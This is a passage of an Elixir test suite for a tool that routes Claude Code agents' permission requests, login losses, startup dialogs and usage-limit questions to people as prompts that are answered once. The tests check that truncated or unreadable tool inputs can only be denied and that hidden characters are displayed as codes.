    Agent.update(said, fn _ -> {:ok, %{status: 1, output: out}} end)
    assert {:refused, {:login, :logged_out}} = Logins.recheck(logins, "work")
    [again] = cued(ctx)
    assert again =~ ~r/\Alogin:work:\d+\z/
    refute again == "login:work:1000"

    assert {:ok, [%{id: ^again, kind: "login", opened_at: opened}]} =
             Prompts.read(prompts, kind: "login")

    assert opened > 1_000 and again == "login:work:#{opened}"
    assert {:refused, :settled} = Prompts.answer(prompts, "login:work:1000", "check", "sam")

    Agent.update(said, fn _ -> logged_in end)
    assert {:ok, :logged_in} = Prompts.answer(prompts, again, "check", "sam")
    assert cued(ctx) == [again]
    assert {:ok, []} = Prompts.read(prompts, kind: "login")

    # Each open stays a row (F-202), its target the prompt's id, which names its refusal (F-205):
    # the second refusal of one account is an open of its own.
    assert {:ok, rows} = Acts.rows(ctx.acts, act: "opened")
    assert Enum.sort(Enum.map(rows, & &1.target)) == Enum.sort(["login:work:1000", again])
    first = Enum.find(rows, &(&1.target == "login:work:1000"))

    assert %{"kind" => "login", "agent" => nil, "opened_at" => 1_000} =
             JSON.decode!(first.detail)

    assert p.opened_at == 1_000
  end

  test "a startup dialog's text shows hidden characters as codes", ctx do
    claude = ScreenStandIn.write!(ctx.dir, "2.1.322", stand_in_idle(), dialogs: [:menu])
    launch = SessionsSetup.launch(ctx, :at_start) |> Keyword.put(:claude, claude)

    assert {:unknown, {:dialog, :start_menu}} =
             Sessions.start(ctx.sessions, "alpha", ctx.account, launch)

    # The row as a read of such a screen writes it.
    row = Sessions.Table.get(ctx.table, "test", "alpha")
    dialog = Map.put(JSON.decode!(row.dialog), "title", "Trust \u{202E}this")
    :ok = Sessions.Table.update(ctx.table, row.id, dialog: JSON.encode!(dialog))
    assert {:ok, [%{text: text}]} = Prompts.read(ctx.prompts, kind: "dialog")
    assert text =~ "start_menu dialog: Trust \\u202Ethis"
  end

  test "a request of another host has every key of its input, or takes no allow", ctx do
    db = Path.join(ctx.dir, "caf.db")
    {:ok, _} = Sessions.Hosts.open(db)
    {:ok, conn} = Prompts.Hosts.open(db)
    order = fn _host, write -> {:ok, Enum.map(write.(conn), fn _ -> 1 end)} end
    :ok = stop_supervised(Prompts)
    opts = ctx.popts ++ [hosts_db: db, host_order: order]
    prompts = start_supervised!({Prompts, opts})

    # Each came whole. The second is too long for a card.
    for {request, input} <- [
          {"r1", ~s({"timeout":9,"command":"ls"})},
          {"r2", JSON.encode!(%{"command" => String.duplicate("a", 65_536)})}
        ] do
      body = %{"request" => request, "tool" => "Bash", "input" => input, "cut" => false}
      fact = %{kind: "asked", agent: "d9", fence: 1, age: 0, body: body}
      {:ok, [], [_cue]} = Prompts.Hosts.apply_fact(conn, "mac", fact)
    end

    assert {:ok, [keys, long]} = Prompts.read(prompts)
    assert keys.text == "on host mac: " <> asks("Bash", "command: ls\ntimeout: 9")
    assert keys.options == ["allow", "deny"]
    assert long.text =~ ~s(leaves out "command")
    assert %{options: ["deny"], refuses: %{"allow" => _}} = long
    assert {:refused, {:withheld, _}} = Prompts.answer(prompts, long.id, "allow", "sam")
    assert {:ok, :stored} = Prompts.answer(prompts, long.id, "deny", "sam")
  end

  # F-891: the test plays the node of the host, and the link that stores an order for it.
  test "a request of an agent on another host is answered once, and says what became of the answer",
       ctx do
    me = self()
    db = Path.join(ctx.dir, "caf.db")
    {:ok, _} = Sessions.Hosts.open(db)
    {:ok, conn} = Prompts.Hosts.open(db)

    order = fn host, write ->
      orders = write.(conn)
      send(me, {:orders, host, orders})
      {:ok, Enum.to_list(1..length(orders)//1)}
    end

    :ok = stop_supervised(Prompts)
    opts = ctx.popts ++ [hosts_db: db, host_order: order, tool_input_bound: 24]
    prompts = start_supervised!({Prompts, opts})
    _ = :sys.get_state(prompts, scaled(5_000))
    ctx = %{ctx | prompts: prompts}

    # An answer's own cues may still come, so a new prompt's id is read from its row.
    hear = fn {:ok, [], [cue]} ->
      Prompts.cue(prompts, cue)
      "permission:host:#{List.last(Prompts.Hosts.shown(conn)).id}"
    end

    ask = fn request, input, cut ->
      body = %{"request" => request, "tool" => "Bash", "input" => input, "cut" => cut}
      fact = %{kind: "asked", agent: "d9", fence: 1, age: 0, body: body}
      hear.(Prompts.Hosts.apply_fact(conn, "mac", fact))
    end

    id = ask.("r1", ~s({"command":"ls"}), false)
    assert {:ok, [%{id: ^id, host: "mac", agent: "d9"} = p]} = Prompts.read(prompts)
    assert "permission:host:" <> _ = id
    assert %{kind: "permission", status: "open", options: ["allow", "deny"], deadline: nil} = p
    assert %{tool_name: "Bash", tool_input: ~s({"command":"ls"}), tool_input_cut: false} = p
    assert p.text == "on host mac: " <> asks("Bash", "command: ls")

    assert {:ok, :stored} = Prompts.answer(prompts, id, "allow", "sam")
    assert_receive {:orders, "mac", [%{agent: "d9", kind: "decide", body: body} = order]}
    assert body == %{"request" => "r1", "allow" => true, "by" => "sam"}
    assert {:ok, [%{id: ^id, status: "answering"}]} = Prompts.read(prompts)
    assert {:refused, :settled} = Prompts.answer(prompts, id, "deny", "kim")
    refute_received {:orders, _, _}

    {:ok, [], [cue]} = Prompts.Hosts.settle(conn, "mac", order, "done")
    Prompts.cue(prompts, cue)
    left_open(ctx, id)
    assert {:ok, %{prompts: [closed]}} = Prompts.answered(prompts)
    assert %{id: ^id, status: "answered", by: "sam", choice: "allow", host: "mac"} = closed

    # Cut at the node, or at this inbox's own bound. One cut at the node takes no allow (F-1049).
    late = ask.("r2", ~s({"command":"echo TOKEN), true)
    long = ask.("r3", ~s({"command":"echo a long line"}), false)
    assert {:ok, [%{id: ^late} = late_p, %{id: ^long} = long_p]} = Prompts.read(prompts)
    assert %{tool_input: ~s({"command":"echo TOKEN), tool_input_cut: true} = late_p
    assert late_p.text =~ ~s(cut on its host, so nobody can allow it here)
    assert late_p.text =~ ~s(\n{"command":"echo TOKEN\n)
    assert %{options: ["deny"], refuses: %{"allow" => _}} = late_p
    assert {:refused, {:withheld, _}} = Prompts.answer(prompts, late, "allow", "sam")
    assert %{tool_input: ~s({"command":"echo a long ), tool_input_cut: true} = long_p
    assert long_p.text == "on host mac: " <> asks("Bash", "command: echo a long line")
    assert long_p.options == ["allow", "deny"]

    # Over before the answer came: the person is told until they hide it.
    assert {:ok, :stored} = Prompts.answer(prompts, late, {"deny", "Not now."}, "sam")
    assert_receive {:orders, "mac", [%{body: %{"deny" => "Not now."} = body} = order]}
    refute inspect(body) =~ "TOKEN"
    {:ok, [], [cue]} = Prompts.Hosts.settle(conn, "mac", order, "refused")
    Prompts.cue(prompts, cue)
    assert {:refused, {:status, "stale"}} = Prompts.answer(prompts, late, "allow", "sam")
    assert {:ok, [%{id: ^late, status: "stale", options: []} = p, _]} = Prompts.read(prompts)
    assert p.text =~ "The request was over. Your answer changed nothing"
    assert {:ok, _} = Prompts.hide(prompts, late, "sam")

    # Closed there, by nobody here.
    over = %{kind: "over", agent: "d9", fence: 1, body: %{"request" => "r3"}}
    {:ok, [], [cue]} = Prompts.Hosts.apply_fact(conn, "mac", over)
    Prompts.cue(prompts, cue)
    left_open(ctx, long)
    assert {:ok, %{prompts: [%{id: ^long} = closed, _]}} = Prompts.answered(prompts)
    assert %{status: "closed", by: {:framework, :withdrawn}} = closed

    # Nobody allows what can't be read.
    fact = %{kind: "asked", agent: "d9", fence: 1, age: 0, body: %{"request" => "r4"}}
    {:ok, [], cues, _} = Prompts.Hosts.passed(conn, "mac", fact)
    id = hear.({:ok, [], cues})
    assert {:ok, [%{options: ["deny"]} = p]} = Prompts.read(prompts, hidden: false)

    assert p.text =~
             "on host mac: a tool that could not be read. Its input is not known, so nobody"

    assert {:refused, :input_not_known} = Prompts.answer(prompts, id, "allow", "sam")
    assert {:ok, :stored} = Prompts.answer(prompts, id, "deny", "sam")
  end

  # F-891: nobody can answer it, so it stays until a person has seen it and hides it.
  test "an allow on another host whose call nobody knows of is told until a person hides it",
       ctx do
    db = Path.join(ctx.dir, "caf.db")
    {:ok, conn} = Prompts.Hosts.open(db)
    :ok = stop_supervised(Prompts)
    prompts = start_supervised!({Prompts, ctx.popts ++ [hosts_db: db]})
    _ = :sys.get_state(prompts, scaled(5_000))
    ctx = %{ctx | prompts: prompts}

    tell = fn host, agent, call ->
      body = %{
        "grant" => 1,
        "account" => "work",
        "session" => "s",
        "call" => call,
        "tool" => "Bash"
      }

      fact = %{kind: "allow_unknown", agent: agent, fence: 0, age: 0, body: body}
      {:ok, [], [cue]} = Prompts.Hosts.apply_fact(conn, host, fact)
      Prompts.cue(prompts, cue)
      [id] = cued(ctx)
      id
    end

    id = tell.("mac", "d9", "toolu_1")
    other = tell.("pi", "", "toolu_1")

    assert {:ok, [p, %{id: ^other, host: "pi", agent: nil}]} = Prompts.read(prompts)
    assert %{id: ^id, kind: "denied", status: "unknown", host: "mac", agent: "d9"} = p
    assert %{options: [], tool_name: "Bash", tool_input: nil, rule: nil, once: nil} = p
    assert p.allow_reaches == nil
    assert p.text =~ "it is not known whether the Bash call that you allowed once on host mac ran"

    for choice <- ["allow", "deny"] do
      assert {:refused, {:status, "unknown"}} = Prompts.answer(prompts, id, choice, "sam")
    end

    assert {:refused, :no_prompt} = Prompts.answer(prompts, "denied:host:99", "deny", "sam")
    assert {:ok, %{by: "sam"}} = Prompts.hide(prompts, id, "sam")
    assert {:ok, [%{id: ^other}]} = Prompts.read(prompts, hidden: false)
  end

  # F-891: one account lost on two other hosts is two prompts beside the workstation's own, whose
  # id is the one an earlier build gave it, so its open prompt and a stored answer stay its own.
  test "an account logged out on three hosts is three prompts, each closed by its own host",
       ctx do
    db = Path.join(ctx.dir, "caf.db")
    {:ok, accounts} = Accounts.new(Path.join(ctx.dir, "home"), ["work"])
    {:ok, conn} = Logins.Table.open(db)
    out = %{state: "logged_out", checked_at: 1_000, refused_at: 1_000}
    Logins.Table.put(conn, "work", out)

    tell = fn host, n, state, at ->
      body = %{"account" => "work", "state" => state, "refused_at" => at}
      fact = %{kind: "login", n: n, body: body}
      {:ok, [], [cue]} = Logins.Hosts.apply_fact(conn, "test", host, fact)
      cue
    end

    run = fn _ -> {:ok, %{status: 0, output: ~s({"loggedIn": true})}} end
    logins = start_supervised!({Logins, accounts: accounts, host: "test", db: db, run: run})
    :ok = stop_supervised(Prompts)
    prompts = start_supervised!({Prompts, ctx.popts ++ [logins: logins, logins_db: db]})
    ctx = %{ctx | prompts: prompts}
    assert cued(ctx) == ["login:work:1000"]

    Prompts.cue(prompts, tell.("mac", 1, "logged_out", 2_000))
    assert cued(ctx) == ["login:mac:work:2000"]
    Prompts.cue(prompts, tell.("pi", 1, "expired", 3_000))
    assert cued(ctx) == ["login:pi:work:3000"]

    assert {:ok, [own, mac, pi]} = Prompts.read(prompts, kind: "login")
    assert own.id == "login:work:1000" and own.text =~ "account work is not logged in ("
    assert mac.text =~ "account work is not logged in on host mac (logged_out)"
    assert pi.text =~ "on host pi (expired)"

    # Another host's check is not the instance's to run: the prompt stays open.
    assert {:refused, {:on_host, "mac"}} = Prompts.answer(prompts, mac.id, "check", "sam")
    assert {:ok, [_, %{id: "login:mac:work:2000"}, _]} = Prompts.read(prompts, kind: "login")
    assert {:refused, :no_prompt} = Prompts.answer(prompts, "login:nas:work:1", "check", "sam")

    # Its own host tells it logged in, and the other two stay.
    Prompts.cue(prompts, tell.("mac", 2, "logged_in", nil))
    assert cued(ctx) == [mac.id]
    assert {:refused, :settled} = Prompts.answer(prompts, mac.id, "check", "sam")
    assert {:ok, [%{id: "login:work:1000"}, _]} = Prompts.read(prompts, kind: "login")
    assert {:ok, :logged_in} = Prompts.answer(prompts, own.id, "check", "sam")
    assert {:ok, [%{id: "login:pi:work:3000"}]} = Prompts.read(prompts, kind: "login")
  end

  # Prompt.tla's AnswerNow and WithdrawNow: an ask is answered or withdrawn, once.
  test "an ask is answered once, or withdrawn once", ctx do
    q = %{
      "header" => "Base",
      "question" => "Rebase or merge?",
      "multiSelect" => false,
      "options" => [
        %{"label" => "Rebase", "description" => "a straight history"},
        %{"label" => "Merge", "description" => "keeps the merge"}
      ]
    }

    {:ok, {:asked, one}} = Mailbox.ask(ctx.mailbox, "d1", [q])
    assert cued(ctx) == ["ask:#{one}"]
    {:ok, {:asked, two}} = Mailbox.ask(ctx.mailbox, "d1", [q])
    assert cued(ctx) == ["ask:#{two}"]

    assert {:ok, [a, _]} = Prompts.read(ctx.prompts, kind: "ask")
    assert %{id: "ask:" <> _, agent: "d1", text: "Base: Rebase or merge?", options: [^q]} = a

    answer = [%{"labels" => ["Rebase"], "text" => ""}]
    assert {:ok, {:queued, _}} = Prompts.answer(ctx.prompts, "ask:#{one}", answer, "sam")
    assert {:refused, :settled} = Prompts.answer(ctx.prompts, "ask:#{one}", answer, "sam")

    withdraw = {:withdraw, "Dismissed."}
    assert {:ok, {:queued, _}} = Prompts.answer(ctx.prompts, "ask:#{two}", withdraw, "sam")
    assert {:refused, :settled} = Prompts.answer(ctx.prompts, "ask:#{two}", answer, "sam")
    assert {:refused, :settled} = Prompts.answer(ctx.prompts, "ask:#{two}", withdraw, "sam")
    assert {:ok, []} = Prompts.read(ctx.prompts)

    # F-179's new-4: who answered an ask, and who withdrew one, is its row in `Acts`.
    assert {:ok, [answered, withdrawn]} = Acts.rows(ctx.acts, act: "answer")
    assert %{actor: "sam", target: "d1", outcome: "verified"} = answered

    assert %{"kind" => "ask", "choice" => [%{"labels" => ["Rebase"]}]} =
             JSON.decode!(answered.detail)

    assert %{"choice" => ["withdraw", "Dismissed."]} = JSON.decode!(withdrawn.detail)
  end

  # Dialog.tla's answer through the inbox: the dialog the pane shows is a prompt with its
  # options, pressed once.
  test "a startup dialog is a prompt, answered once by its label", ctx do
    claude = ScreenStandIn.write!(ctx.dir, "2.1.322", stand_in_idle(), dialogs: [:trust])
    launch = SessionsSetup.launch(ctx, :at_start) |> Keyword.put(:claude, claude)

    assert {:unknown, {:dialog, :trust}} =
             Sessions.start(ctx.sessions, "alpha", ctx.account, launch)

    Prompts.cue(ctx.prompts, %{topic: "sessions:test"})
    assert_receive {:prompts, %{topic: "prompts", ids: ["dialog:alpha:" <> _ = id]}}

    assert {:ok, [%{id: ^id, kind: "dialog", agent: "alpha", parent: nil} = p]} =
             Prompts.read(ctx.prompts)

    assert %{text: "trust dialog", options: ["No, exit", @trust], deadline: nil} = p
    # No delegate asked: no one is told.
    assert notices(ctx, "main") == []

    assert {:refused, {:bad, :choice}} = Prompts.answer(ctx.prompts, id, "Yes", "sam")
    assert {:ok, :sent} = Prompts.answer_startup(ctx.prompts, "alpha", "trust", @trust, "sam")
    assert {:refused, :settled} = Prompts.answer(ctx.prompts, id, @trust, "sam")

    assert {:refused, :settled} =
             Prompts.answer_startup(ctx.prompts, "alpha", "trust", @trust, "sam")

    assert {:refused, :no_prompt} =
             Prompts.answer_startup(ctx.prompts, "nobody", "trust", @trust, "sam")
  end

  # F-563, `Login.tla`: a turn that ends on a lost login, as either line, marks the account once
  # and opens its one login prompt, which says a lapsed plan looks the same; nothing is typed
  # into the session while it shows the line. A recheck that finds the account logged in
  # settles the prompt; the line stays drawn and is not marked again until a person's `/login`
  # clears it, after which the session takes text again.
  for reason <- [:expired, :logged_out] do
    test "a session's screen that shows the login lost (#{reason}) is one login prompt", ctx do
      me = self()
      reason = unquote(reason)
      db = Path.join(ctx.dir, "caf.db")
      {:ok, accounts} = Accounts.new(Path.join(ctx.dir, "home"), ["work"])
      said = {:ok, %{status: 0, output: ~s({"loggedIn": true})}}
      notify = &send(me, {:cue, &1})
      lopts = [accounts: accounts, host: "test", db: db, run: fn _ -> said end, notify: notify]
      logins = start_supervised!({Logins, lopts})

      lost = fn account, why, session ->
        send(me, {:lost, account, why})
        Logins.lost(logins, account, why, session: session, timeout: scaled(5_000))
      end

      :ok = stop_supervised(:dialogs)
      opts = Keyword.merge(ctx.opts, inlet: ctx.inlet, look: 50, logged_out: lost)
      sessions = start_supervised!(Supervisor.child_spec({Sessions, opts}, id: :lost))
      :ok = stop_supervised(Prompts)
      popts = Keyword.put(ctx.popts, :sessions, sessions) ++ [logins: logins, logins_db: db]
      ctx = %{ctx | prompts: start_supervised!({Prompts, popts}), sessions: sessions}

      claude = ScreenStandIn.write!(ctx.dir, "2.1.322", stand_in_idle(), logged_out: reason)
      launch = SessionsSetup.launch(ctx, :at_start) |> Keyword.put(:claude, claude)
      assert {:ok, _} = Sessions.start(sessions, "alpha", ctx.account, launch)
      type = [release: "2.1.322", buffer: "caf-t", turn: fn -> :ok end]
      assert {:ok, :sent} = Inlet.type(ctx.inlet, "alpha", "hello", type)

      {:ok, [%{id: "login:work:" <> _ = id, kind: "login", options: ["check"]} = p]} =
        prompts_until(ctx, &(&1 != []))

      assert p.text =~ "account work lost its login in a session (#{reason})"
      assert p.text =~ "its plan may also have lapsed"
      assert_received {:lost, "work", ^reason}

      assert {:refused, {:logged_out, ^reason}} =
               Inlet.type(ctx.inlet, "alpha", "go on", type)

      # The look records the line on the row once the mark answered, so later looks leave it.
      recorded = fn ->
        row = Sessions.Table.get(ctx.table, "test", "alpha")
        if field = Sessions.Agents.logged_out(row), do: {:ok, field}
      end

      reason_text = Atom.to_string(reason)
      assert {:ok, %{"reason" => ^reason_text}} = await(recorded)
      assert {:ok, :logged_in} = Prompts.answer(ctx.prompts, id, "check", "sam")
      assert {:ok, []} = prompts_until(ctx, &(&1 == []))

      {:ok, panes} = Tmux.list_panes(ctx.server)
      pane = Enum.find_value(panes, &(&1.tag == "alpha" && &1.pane))
      assert {:ok, :sent} = Tmux.write(ctx.server, pane, "alpha", {:text, "/login"})
      assert {:ok, :sent} = Tmux.write(ctx.server, pane, "alpha", {:keys, ["Enter"]})
      assert {:ok, :sent} = await(fn -> Inlet.type(ctx.inlet, "alpha", "after", type) end)

      # The stand-in records a submit once it read the Enter, after `Inlet` saw the box clear.
      all = ["hello", "/login", "after"]
      assert {:ok, ^all} = await(fn -> {:ok, ScreenStandIn.submitted(ctx.dir)} end, &(&1 == all))
      refute_received {:lost, _, _}
      assert {:ok, []} = Prompts.read(ctx.prompts, kind: "login")
    end
  end

  # F-198, Menu.tla: a numbered menu no rule names, on a running main session's screen, is a
  # dialog prompt with its options and esc, no default and no deadline, pressed once by a
  # person's label with the marker read back, and gone once the screen no longer shows it.
  test "a menu on a running screen is a dialog prompt, answered once by its label", ctx do
    [yes, not_now, _] = ScreenStandIn.menu()
    id = menu_prompt(ctx)

    assert {:ok, [%{id: ^id, kind: "dialog", status: "open", agent: "alpha"} = p]} =
             Prompts.read(ctx.prompts)

    assert %{options: [^yes, ^not_now, "Don't show again", "esc"], deadline: nil} = p
    assert p.text =~ "Teach auto mode about your environment? Auto mode works better"

    assert {:refused, {:bad, :choice}} = Prompts.answer(ctx.prompts, id, "Maybe", "sam")
    assert {:ok, :sent} = Prompts.answer(ctx.prompts, id, not_now, "sam")
    assert ScreenStandIn.menu_answer(ctx.dir) == not_now
    assert {:refused, :settled} = Prompts.answer(ctx.prompts, id, yes, "sam")
    assert {:ok, []} = prompts_until(ctx, &(&1 == []))
  end

  # F-1014: Claude Code's sentence stands where the command would. An older page still has a Yes.
  for release <- ["2.1.322", "2.1.354"] do
    test "a menu on #{release} that withholds its text takes no Yes, and says why", ctx do
      id = menu_prompt(ctx, unquote(release), permission: :withheld)
      {:ok, [card]} = Prompts.read(ctx.prompts)
      assert card.options == ["No", "esc"]
      assert card.text =~ "(value cannot be shown in full"
      assert card.text =~ "Claude Code shows none of this text"

      assert {:refused, {:withheld, words}} = Prompts.answer(ctx.prompts, id, "Yes", "sam")
      assert words =~ "at the agent's terminal"
      assert card.refuses == %{"Yes" => words}
      assert {:refused, {:bad, :choice}} = Prompts.answer(ctx.prompts, id, "Maybe", "sam")

      # The press itself refuses it too, whoever asks for it.
      ["dialog", "alpha", at, "menu"] = String.split(id, ":")

      assert {:refused, {:withheld, ^words}} =
               Sessions.answer_menu(ctx.sessions, "alpha", String.to_integer(at), "Yes",
                 by: "sam",
                 press: 5_000
               )

      assert ScreenStandIn.menu_answer(ctx.dir) == nil
      assert {:ok, :sent} = Prompts.answer(ctx.prompts, id, "No", "sam")
      assert ScreenStandIn.menu_answer(ctx.dir) == "No"
    end
  end

  test "a menu answered esc is Escape, and one answered at the viewer leaves the inbox", ctx do
    id = menu_prompt(ctx)
    assert {:ok, :sent} = Prompts.answer(ctx.prompts, id, "esc", "sam")
    assert ScreenStandIn.menu_answer(ctx.dir) == "esc"
    assert {:ok, []} = prompts_until(ctx, &(&1 == []))

    # A second session, whose menu a person answers at its viewer first.
    claude = ScreenStandIn.write!(ctx.dir, "2.1.322", stand_in_idle(), menu: true)
    launch = SessionsSetup.launch(ctx, :at_start) |> Keyword.put(:claude, claude)
    assert {:ok, _} = Sessions.start(ctx.sessions, "main", ctx.account, launch)
    {:ok, [%{id: "dialog:main:" <> _ = other}]} = prompts_until(ctx, &(&1 != []))
    {:ok, panes} = Tmux.list_panes(ctx.server)
    pane = Enum.find_value(panes, &(&1.tag == "main" && &1.pane))
    assert {:ok, :sent} = Tmux.write(ctx.server, pane, "main", {:keys, ["Enter"]})
    assert {:ok, []} = prompts_until(ctx, &(&1 == []))
    assert {:refused, :settled} = Prompts.answer(ctx.prompts, other, "Yes", "sam")
  end

  # F-206: a start that shows two menus no rule names one after the other is two prompts, each
  # keyed by its read; the first's id is settled once the second shows, and the start goes on.
  test "each menu of one start is its own prompt, answered in turn", ctx do
    claude = ScreenStandIn.write!(ctx.dir, "2.1.322", stand_in_idle(), dialogs: [:menu, :menu2])
    launch = SessionsSetup.launch(ctx, :at_start) |> Keyword.put(:claude, claude)

    assert {:unknown, {:dialog, :start_menu}} =
             Sessions.start(ctx.sessions, "alpha", ctx.account, launch)

    {:ok, [%{id: first, status: "open"}]} = prompts_until(ctx, &(&1 != []))
    assert first =~ ~r/^dialog:alpha:\d+:start_menu$/
    assert {:ok, :sent} = Prompts.answer(ctx.prompts, first, "Not now", "sam")

    {:ok, [%{id: second, status: "open", text: text}]} =
      prompts_until(ctx, &match?([%{id: id}] when id != first, &1))

    assert second =~ ~r/^dialog:alpha:\d+:start_menu$/
    assert text =~ Enum.at(ScreenStandIn.menu_titles(), 1)
    # The lines under the title are in the text too (F-997).
    assert text =~ "Auto mode works better when it knows your environment."
    assert {:refused, :settled} = Prompts.answer(ctx.prompts, first, "Yes", "sam")
    assert {:ok, :sent} = Prompts.answer(ctx.prompts, second, "Yes", "sam")
    assert ScreenStandIn.menu_answers(ctx.dir) == ["Not now", "Yes"]
    assert {:ok, []} = prompts_until(ctx, &(&1 == []))
  end

  # F-1097: Claude Code's question about a directory of `--add-dir` is a card like the other
  # startup dialogs: its kind, the directory in its text, its two options, and its delegate's
  # parent told once. Its id names the read. The Yes sends the delegate's brief.
  test "an added directory's dialog is a prompt, told to the parent, whose Yes goes on", ctx do
    claude = ScreenStandIn.write!(ctx.dir, "2.1.354", stand_in_idle(), dialogs: [:add_dir])

    launch =
      SessionsSetup.launch(ctx, :at_start)
      |> Keyword.merge(claude: claude, kind: :delegate, parent: "main", project: "app")

    due = Sessions.due_dir(ctx.dir, "d1")

    assert {:unknown, {:dialog, :add_dir}} =
             Sessions.start(ctx.sessions, "d1", ctx.account, launch)

    {:ok, [%{id: id} = p]} = prompts_until(ctx, &(&1 != []))
    assert id =~ ~r/^dialog:d1:\d+:add_dir$/
    assert %{kind: "dialog", status: "open", agent: "d1", parent: "main", deadline: nil} = p
    assert p.text == "add_dir dialog: #{due}"
    assert p.options == ["No, exit", "Yes, add it"]
    assert [%{text: told}] = notices(ctx, "main")
    assert told =~ "add_dir dialog"

    assert {:ok, :sent} =
             Prompts.answer_startup(ctx.prompts, "d1", "add_dir", "Yes, add it", "sam")

    assert {:refused, :settled} = Prompts.answer(ctx.prompts, id, "Yes, add it", "sam")
    assert ScreenStandIn.added(ctx.dir) == [{"yes", due}]
    assert {:ok, []} = prompts_until(ctx, &(&1 == []))
  end

  # A main session started on the menu screen: its prompt's id once a read of its pane found it.
  defp menu_prompt(ctx, release \\ "2.1.322", drawn \\ [menu: true]) do
    claude = ScreenStandIn.write!(ctx.dir, release, stand_in_idle(), drawn)
    launch = SessionsSetup.launch(ctx, :at_start) |> Keyword.put(:claude, claude)
    assert {:ok, _} = Sessions.start(ctx.sessions, "alpha", ctx.account, launch)
    {:ok, [%{id: "dialog:alpha:" <> _ = id}]} = prompts_until(ctx, &(&1 != []))
    assert String.ends_with?(id, ":menu")
    id
  end

  # The inbox read at each owner's cue, as `Cues` hands them on, until `done?` holds. A menu
  # shows only once its stand-in drew it and a look of `Sessions` read the pane, which load
  # lengthens (F-320).
  defp prompts_until(ctx, done?) do
    await(
      fn ->
        flush_cues()
        Prompts.cue(ctx.prompts, %{topic: "sessions:test"})

        case Prompts.read(ctx.prompts) do
          {:ok, ps} -> if done?.(ps), do: {:ok, ps}, else: ps
          other -> other
        end
      end,
      scaled(5_000)
    )
  end

  # F-186: the usage limit's two prompts are the agent row's step, answered once through
  # `Sessions`, its one writer.
  # F-416c (`Limit.tla`'s AnswerAccount): the mains of one account's pool are one prompt, both
  # ticked; the answer is the mains to move, each row answered once, the others waiting. F-441:
  # its deadline is the earliest of its mains'.
  test "the mains far from an account's reset are one prompt, answered with the ones to move",
       ctx do
    {:ok, table} = Sessions.Table.open(Path.join(ctx.dir, "caf.db"))

    for {name, deadline} <- [{"alpha", 5_000}, {"beta", 4_000}] do
      row = %{host: "test", name: name, socket: name, account: "work", cwd: ctx.dir}
      id = Sessions.Table.starting(table, Map.merge(row, %{role: "parent", resume: nil}))
      Sessions.Table.update(table, id, status: "running")

      asked = %{"until" => 9, "step" => "prompt", "window" => "seven_day", "away" => 9}
      fields = %{"move_to" => "spare", "pool" => "work:9", "why" => "far", "deadline" => deadline}
      assert {:ok, _} = Sessions.put_limit(ctx.sessions, name, Map.merge(asked, fields))
    end

    Prompts.cue(ctx.prompts, %{topic: "sessions:test"})

    assert {:ok, [%{id: "limit:account:work:9" = id, deadline: 4_000} = prompt]} =
             Prompts.read(ctx.prompts, kind: "limit")

    assert %{options: ~w(alpha beta wait), ticked: ~w(alpha beta), agent: nil} = prompt
    assert prompt.text =~ "alpha to spare, beta to spare"
    assert prompt.text =~ "unanswered, none moves: each goes on at the deadline if its screen"
    assert prompt.text =~ "the deadline shown is the earliest of its mains'"
    assert {:refused, {:bad, :choice}} = Prompts.answer(ctx.prompts, id, ["gamma"], "sam")

    assert {:refused, {:bad, :choice}} =
             Prompts.answer(ctx.prompts, id, ["alpha", "alpha"], "sam")

    assert {:ok, %{moving: ["alpha"]}} = Prompts.answer(ctx.prompts, id, ["alpha"], "sam")
    assert {:refused, :settled} = Prompts.answer(ctx.prompts, id, "wait", "sam")

    steps =
      for name <- ~w(alpha beta),
          do: Sessions.Limit.of(Sessions.Table.get(table, "test", name))["step"]

    assert steps == ["move", "look"]
    assert {:ok, []} = Prompts.read(ctx.prompts, kind: "limit")

    # "wait" moves none.
    for name <- ~w(alpha beta) do
      l = Sessions.Limit.of(Sessions.Table.get(table, "test", name))
      again = Map.merge(l, %{"step" => "prompt", "until" => 10, "pool" => "work:10"})
      assert {:ok, _} = Sessions.put_limit(ctx.sessions, name, again)
    end

    Prompts.cue(ctx.prompts, %{topic: "sessions:test"})
    assert {:ok, [%{id: "limit:account:work:10" = id}]} = Prompts.read(ctx.prompts, kind: "limit")
    assert {:ok, %{moving: []}} = Prompts.answer(ctx.prompts, id, "wait", "sam")

    steps =
      for name <- ~w(alpha beta),
          do: Sessions.Limit.of(Sessions.Table.get(table, "test", name))["step"]

    assert steps == ["look", "look"]
  end

  # F-1089 (`Share.tla`'s Shown): a main at its account's weekly share is one `limit` prompt with
  # no deadline, answered through `Sessions`; a limit that takes hold shows its own in its place.
  test "a main's share prompt is a limit prompt with move and stay", ctx do
    {:ok, table} = Sessions.Table.open(Path.join(ctx.dir, "caf.db"))
    row = %{host: "test", name: "alpha", socket: "alpha", account: "work", cwd: ctx.dir}
    row_id = Sessions.Table.starting(table, Map.merge(row, %{role: "parent", resume: nil}))
    Sessions.Table.update(table, row_id, status: "running")
    until = 1_800_000_000
    entry = %{"until" => until, "to" => "spare", "used" => 91.4, "opened_at" => 5}
    entry = Map.put(entry, "step", "ask")
    assert {:ok, _} = Sessions.put_share(ctx.sessions, "alpha", "work", entry, nil)
    Prompts.cue(ctx.prompts, %{topic: "sessions:test"})

    id = "limit:share:alpha:work:#{until}"
    assert {:ok, [%{id: ^id} = prompt]} = Prompts.read(ctx.prompts, kind: "limit")

    assert %{agent: "alpha", options: ~w(move stay), status: "open", deadline: nil} = prompt
    assert prompt.opened_at == 5

    assert prompt.text ==
             "move alpha from account work to account spare? work has used 91 % of its weekly " <>
               "allowance, which resets at 2027-01-15 08:00:00Z; move starts the move, stay " <>
               "leaves it on work and asks no more before that reset; unanswered, it stays"

    # OnePrompt.
    far = %{"until" => 9, "step" => "prompt", "why" => "far", "move_to" => "spare"}
    far = Map.merge(far, %{"pool" => "work:9", "deadline" => nil})
    assert {:ok, _} = Sessions.put_limit(ctx.sessions, "alpha", far)
    Prompts.cue(ctx.prompts, %{topic: "sessions:test"})
    assert {:ok, [%{id: "limit:account:work:9"}]} = Prompts.read(ctx.prompts, kind: "limit")
    assert {:refused, :settled} = Prompts.answer(ctx.prompts, id, "move", "sam")

    assert {:ok, _} = Sessions.put_limit(ctx.sessions, "alpha", nil)
    Prompts.cue(ctx.prompts, %{topic: "sessions:test"})
    assert {:ok, [%{id: ^id}]} = Prompts.read(ctx.prompts, kind: "limit")
    assert {:refused, {:bad, :choice}} = Prompts.answer(ctx.prompts, id, "go_on", "sam")
    assert {:ok, _} = Prompts.answer(ctx.prompts, id, "stay", "sam")
